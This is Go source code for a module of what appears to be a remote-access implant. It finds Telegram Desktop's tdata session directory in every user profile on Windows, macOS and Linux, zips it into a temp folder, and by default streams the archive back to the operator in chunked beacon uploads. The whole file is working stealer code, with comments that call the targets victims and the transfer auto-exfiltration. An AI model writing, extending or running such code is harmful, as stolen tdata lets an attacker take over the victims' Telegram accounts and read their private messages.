//go:build linux || windows || darwin
// +build linux windows darwin

package main

// telegram_pack: locate Telegram Desktop's tdata directory, archive it into a
// zip on the target under a bounded size budget, and report the archive path,
// size and entry count so the operator can pull it with the normal file
// download task. A running Telegram client holds the tdata files with sharing
// restrictions on Windows; individual unreadable files are counted and
// reported rather than silently dropped or falsely reported as packed.
// Owned by the optional "collection" module.

import (
	"archive/zip"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path"
	"path/filepath"
	"runtime"
	"strings"
	"time"
)

const (
	telegramPackDefaultMaxBytes = 256 * 1024 * 1024
	telegramPackHardMaxBytes    = 4 * 1024 * 1024 * 1024
	telegramPackMaxFiles        = 20000
	// Auto-exfil: the archive is streamed back in raw chunks no larger than the
	// server's per-result base64 budget, so every chunk fits one beacon frame.
	telegramPackUploadChunk = 256 * 1024
	// Bounded self-exfil size. A larger archive must be pulled with the normal
	// file download channel (keep mode), never silently truncated or dropped.
	telegramPackAutoMaxSize = 32 * 1024 * 1024
	// Keep the pending-result queue (16 MiB aggregate, 1024 entries) below half
	// while streaming so other tasks' results are never evicted by the archive.
	telegramPackQueueHighWater = maxPendingResultBytes / 2
	// Streaming deadline: how long the task may wait for the beacon loop to
	// drain queued chunks when the agent is offline or heavily backlogged.
	telegramPackStreamTimeout = 5 * time.Minute
)

type telegramPackOptions struct {
	ExplicitPath string
	MaxBytes     int64
	// Exfil is true when the operator did not pin the archive on the target
	// with the "keep" token: the packed archive is streamed back over the
	// upload channel by the server (or a caller using the split helper).
	Exfil bool
}

type telegramPackResult struct {
	Source      string   `json:"source"`
	ArchivePath string   `json:"archive_path,omitempty"`
	Size        int64    `json:"size"`
	Entries     int      `json:"entries"`
	Unreadable  int      `json:"unreadable,omitempty"`
	Truncated   bool     `json:"truncated,omitempty"`
	Errors      []string `json:"errors,omitempty"`
	ElapsedMS   int64    `json:"elapsed_ms"`
	// Exfil tells the server to expect streamed upload chunks for this task and
	// commit the assembled archive to the uploads store. false = keep mode.
	Exfil bool `json:"exfil,omitempty"`
}

// telegramTDataCandidates lists candidate tdata directories for the running
// OS, roaming profile first and every local profile as a fallback (the agent
// often runs as SYSTEM whose own profile holds no Telegram data).
func telegramTDataCandidates(goos string, getenv func(string) string, home string) []string {
	var out []string
	seen := map[string]bool{}
	join := func(elem ...string) string {
		if goos == "windows" {
			return strings.Join(elem, `\`)
		}
		return path.Join(elem...)
	}
	clean := func(p string) string {
		if goos == "windows" {
			return strings.ReplaceAll(path.Clean(strings.ReplaceAll(p, `\`, `/`)), `/`, `\`)
		}
		return path.Clean(p)
	}
	add := func(p string) {
		if p == "" {
			return
		}
		key := strings.ToLower(clean(p))
		if seen[key] {
			return
		}
		seen[key] = true
		out = append(out, p)
	}
	addTData := func(home string) {
		switch goos {
		case "windows":
			add(join(home, "AppData", "Roaming", "Telegram Desktop", "tdata"))
		case "darwin":
			add(join(home, "Library", "Application Support", "Telegram Desktop", "tdata"))
		default:
			add(join(home, ".local", "share", "TelegramDesktop", "tdata"))
		}
	}
	if goos == "windows" {
		if appdata := getenv("APPDATA"); appdata != "" {
			add(join(appdata, "Telegram Desktop", "tdata"))
		}
		if home != "" {
			addTData(home)
		}
		drive := getenv("SystemDrive")
		if drive == "" {
			drive = "C:"
		}
		if entries, err := os.ReadDir(filepath.Join(drive+`\`, "Users")); err == nil {
			for _, e := range entries {
				if !e.IsDir() {
					continue
				}
				name := strings.ToLower(e.Name())
				if name == "public" || name == "default" || strings.HasPrefix(name, "default") || name == "all users" {
					continue
				}
				addTData(filepath.Join(drive+`\`, "Users", e.Name()))
			}
		}
		return out
	}
	if home != "" {
		addTData(home)
	}
	if goos == "darwin" {
		if entries, err := os.ReadDir("/Users"); err == nil {
			for _, e := range entries {
				if e.IsDir() && !strings.HasPrefix(e.Name(), ".") {
					addTData(filepath.Join("/Users", e.Name()))
				}
			}
		}
		return out
	}
	if entries, err := os.ReadDir("/home"); err == nil {
		for _, e := range entries {
			if e.IsDir() {
				addTData(filepath.Join("/home", e.Name()))
			}
		}
	}
	addTData("/root")
	return out
}

// parseTelegramPackOptions parses the optional command field. The command may
// be empty (auto-detect), an explicit tdata directory, or "max=<bytes>".
func parseTelegramPackOptions(command string) (telegramPackOptions, error) {
	opts := telegramPackOptions{MaxBytes: telegramPackDefaultMaxBytes, Exfil: true}
	trimmed := strings.TrimSpace(command)
	if trimmed == "" {
		return opts, nil
	}
	for _, part := range strings.Split(trimmed, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		if strings.EqualFold(part, "keep") {
			opts.Exfil = false
			continue
		}
		if strings.HasPrefix(strings.ToLower(part), "exfil=") {
			v := strings.ToLower(strings.TrimSpace(part[6:]))
			switch v {
			case "1", "true", "on", "yes":
				opts.Exfil = true
			case "0", "false", "off", "no":
				opts.Exfil = false
			default:
				return opts, fmt.Errorf("telegram_pack: exfil must be 1 or 0")
			}
			continue
		}
		if strings.HasPrefix(strings.ToLower(part), "max=") {
			var n int64
			if _, err := fmt.Sscanf(part[4:], "%d", &n); err != nil || n < 1024*1024 || n > telegramPackHardMaxBytes {
				return opts, fmt.Errorf("telegram_pack: max must be 1 MiB..%d bytes", int64(telegramPackHardMaxBytes))
			}
			opts.MaxBytes = n
			continue
		}
		if strings.ContainsAny(part, "\x00\r\n") || len(part) > 1024 {
			return opts, fmt.Errorf("telegram_pack: invalid path")
		}
		if opts.ExplicitPath != "" {
			return opts, fmt.Errorf("telegram_pack: only one explicit path is accepted")
		}
		opts.ExplicitPath = part
	}
	return opts, nil
}

// locateTelegramTData returns the first existing tdata directory among the
// explicit path or the auto-detected candidates. An explicit path that does
// not exist is an error rather than a silent fallback.
func locateTelegramTData(opts telegramPackOptions) (string, error) {
	if opts.ExplicitPath != "" {
		fi, err := os.Stat(opts.ExplicitPath)
		if err != nil {
			return "", fmt.Errorf("telegram_pack: %s: %v", opts.ExplicitPath, err)
		}
		if !fi.IsDir() {
			return "", fmt.Errorf("telegram_pack: %s is not a directory", opts.ExplicitPath)
		}
		return opts.ExplicitPath, nil
	}
	home := os.Getenv("USERPROFILE")
	if home == "" {
		home = os.Getenv("HOME")
	}
	for _, cand := range telegramTDataCandidates(runtime.GOOS, os.Getenv, home) {
		if fi, err := os.Stat(cand); err == nil && fi.IsDir() {
			return cand, nil
		}
	}
	return "", fmt.Errorf("telegram_pack: no Telegram Desktop tdata directory found (client not installed or never logged in)")
}

// packTelegramTData archives srcDir into a zip under tempDir. It enforces the
// byte budget (packing stops with Truncated) and counts unreadable files.
func packTelegramTData(srcDir, tempDir string, maxBytes int64) (telegramPackResult, error) {
	res := telegramPackResult{Source: srcDir}
	started := time.Now()
	name := fmt.Sprintf("tdata-%d.zip", started.Unix())
	dst := filepath.Join(tempDir, name)
	out, err := os.Create(dst)
	if err != nil {
		return res, fmt.Errorf("telegram_pack: create archive: %v", err)
	}
	zw := zip.NewWriter(out)
	var written int64
	entries := 0
	unreadable := 0
	var errs []string
	walkErr := filepath.WalkDir(srcDir, func(path string, d os.DirEntry, werr error) error {
		if werr != nil {
			unreadable++
			if len(errs) < 10 {
				errs = append(errs, werr.Error())
			}
			return nil
		}
		if d.IsDir() {
			return nil
		}
		if entries >= telegramPackMaxFiles || written >= maxBytes {
			res.Truncated = true
			return filepath.SkipAll
		}
		info, ierr := d.Info()
		if ierr != nil {
			unreadable++
			return nil
		}
		// Verify the file can be opened before writing its header so a locked
		// tdata map file produces an honest unreadable count, not a bad zip.
		// #nosec G122 -- victim-side collection of the logged-in user's own Telegram tdata tree; WalkDir does not follow directory symlinks and this open is read-only.
		f, oerr := os.Open(path)
		if oerr != nil {
			unreadable++
			if len(errs) < 10 {
				errs = append(errs, filepath.Base(path)+": "+oerr.Error())
			}
			return nil
		}
		rel, rerr := filepath.Rel(srcDir, path)
		if rerr != nil {
			f.Close()
			unreadable++
			return nil
		}
		hdr, herr := zip.FileInfoHeader(info)
		if herr != nil {
			f.Close()
			unreadable++
			return nil
		}
		hdr.Name = "tdata/" + filepath.ToSlash(rel)
		hdr.Method = zip.Deflate
		w, werr := zw.CreateHeader(hdr)
		if werr != nil {
			f.Close()
			return werr
		}
		// Copy at most what is left of the budget; reaching the budget after a
		// partial copy is reported as truncated so the archive stays honest.
		remaining := maxBytes - written
		n, cerr := io.Copy(w, io.LimitReader(f, remaining))
		f.Close()
		written += n
		entries++
		if cerr != nil {
			unreadable++
			if len(errs) < 10 {
				errs = append(errs, filepath.Base(path)+": "+cerr.Error())
			}
			return nil
		}
		if n >= remaining && written >= maxBytes {
			res.Truncated = true
			return filepath.SkipAll
		}
		return nil
	})
	cerr := zw.Close()
	closeErr := out.Close()
	if walkErr != nil && walkErr != filepath.SkipAll {
		_ = os.Remove(dst)
		return res, fmt.Errorf("telegram_pack: walk: %v", walkErr)
	}
	if cerr != nil || closeErr != nil {
		_ = os.Remove(dst)
		return res, fmt.Errorf("telegram_pack: finalize archive: %v / %v", cerr, closeErr)
	}
	fi, serr := os.Stat(dst)
	if serr != nil {
		return res, fmt.Errorf("telegram_pack: stat archive: %v", serr)
	}
	res.ArchivePath = dst
	res.Size = fi.Size()
	res.Entries = entries
	res.Unreadable = unreadable
	res.Errors = errs
	res.ElapsedMS = time.Since(started).Milliseconds()
	return res, nil
}

// telegramPackTempDir returns the bounded temp location for archives. The file
// stays there for the operator to download; it is never auto-deleted by the
// task because the operator needs it after the result returns.
func telegramPackTempDir() string {
	if tmp := os.TempDir(); tmp != "" {
		dir := filepath.Join(tmp, "zshell-telegram-pack")
		_ = os.MkdirAll(dir, 0o700)
		return dir
	}
	return "."
}

// runTelegramPack produces the operator-facing result JSON. When Exfil is
// enabled the archive is streamed back separately by telegramPackStreamUpload;
// the JSON manifest's "exfil":true tells the server to expect those chunks.
func runTelegramPack(opts telegramPackOptions) (string, error) {
	src, err := locateTelegramTData(opts)
	if err != nil {
		return "", err
	}
	res, err := packTelegramTData(src, telegramPackTempDir(), opts.MaxBytes)
	if err != nil {
		return "", err
	}
	res.Exfil = opts.Exfil
	payload, merr := json.Marshal(res)
	if merr != nil {
		return "", fmt.Errorf("telegram_pack: encode result: %v", merr)
	}
	return string(payload), nil
}

// pendingResultBytes reports the base64 output queued for the next beacons.
func pendingResultBytes() int {
	pendingMu.Lock()
	defer pendingMu.Unlock()
	total := 0
	for i := range pendingResults {
		total += len(pendingResults[i].Output)
	}
	return total
}

// telegramPackStreamUpload queues the archive at archivePath as upload-channel
// results for task (r.Type="upload", base64 output, r.Offset=byte offset,
// r.Size=chunk length, r.Filename=archive base name, r.MAC=chain link). It
// blocks while the pending-result queue is above telegramPackQueueHighWater so
// other tasks' results are never evicted, nudges the beacon loop after each
// chunk, and stops honestly on deadline or operator abort. It never removes the
// archive on the target.
func telegramPackStreamUpload(task Task, archivePath string, deadline time.Time) (queued int, total int, err error) {
	f, err := os.Open(archivePath)
	if err != nil {
		return 0, 0, fmt.Errorf("telegram_pack: open archive for upload: %v", err)
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil {
		return 0, 0, fmt.Errorf("telegram_pack: stat archive for upload: %v", err)
	}
	size := fi.Size()
	if size <= 0 {
		return 0, 0, fmt.Errorf("telegram_pack: archive is empty")
	}
	if size > telegramPackAutoMaxSize {
		return 0, 0, fmt.Errorf("telegram_pack: archive %d bytes exceeds auto-exfil cap %d; rerun with keep and pull the archive with file download", size, int64(telegramPackAutoMaxSize))
	}
	const chunk = telegramPackUploadChunk
	n := (size + chunk - 1) / chunk
	base := filepath.Base(archivePath)
	for i := int64(0); i < n; i++ {
		if isTaskAborted(task.ID) {
			return queued, int(n), fmt.Errorf("telegram_pack: auto-exfil aborted after %d/%d chunks; archive remains at %s", queued, n, archivePath)
		}
		// Backpressure: wait for the beacon loop to drain the queue before
		// adding another chunk. An offline agent must not grow memory unbounded.
		for pendingResultBytes() > telegramPackQueueHighWater {
			if time.Now().After(deadline) {
				return queued, int(n), fmt.Errorf("telegram_pack: auto-exfil timed out after %d/%d chunks (beacon backlog); archive remains at %s", queued, n, archivePath)
			}
			time.Sleep(100 * time.Millisecond)
		}
		buf := make([]byte, chunk)
		off := i * chunk
		read, rerr := io.ReadFull(f, buf)
		if rerr != nil && rerr != io.ErrUnexpectedEOF {
			return queued, int(n), fmt.Errorf("telegram_pack: read archive at offset %d: %v", off, rerr)
		}
		data := buf[:read]
		mac := fileChunkMAC(fileChainKey(), chainPrev(task.ID), data)
		chainCommit(task.ID, mac)
		enqueueResult(TaskResult{
			TaskID:   task.ID,
			Type:     "upload",
			Output:   base64.StdEncoding.EncodeToString(data),
			Encoding: "base64",
			Offset:   off,
			Size:     int64(read),
			Filename: base,
			MAC:      fmt.Sprintf("%x", mac),
		})
		queued++
		wakeBeaconLoop()
	}
	return queued, int(n), nil
}

func handleTelegramPack(task Task, res *TaskResult) {
	opts, err := parseTelegramPackOptions(task.Command)
	if err != nil {
		res.Error = err.Error()
		return
	}
	out, err := runTelegramPack(opts)
	if err != nil {
		res.Error = err.Error()
		return
	}
	if opts.Exfil {
		// Parse the result to find the archive path that runTelegramPack wrote.
		var packed telegramPackResult
		if jerr := json.Unmarshal([]byte(out), &packed); jerr != nil || packed.ArchivePath == "" {
			res.Error = "telegram_pack: archive path missing from pack result"
			return
		}
		_, _, cerr := telegramPackStreamUpload(task, packed.ArchivePath, time.Now().Add(telegramPackStreamTimeout))
		if cerr != nil {
			res.Error = cerr.Error()
			return
		}
	}
	res.Output = out
}
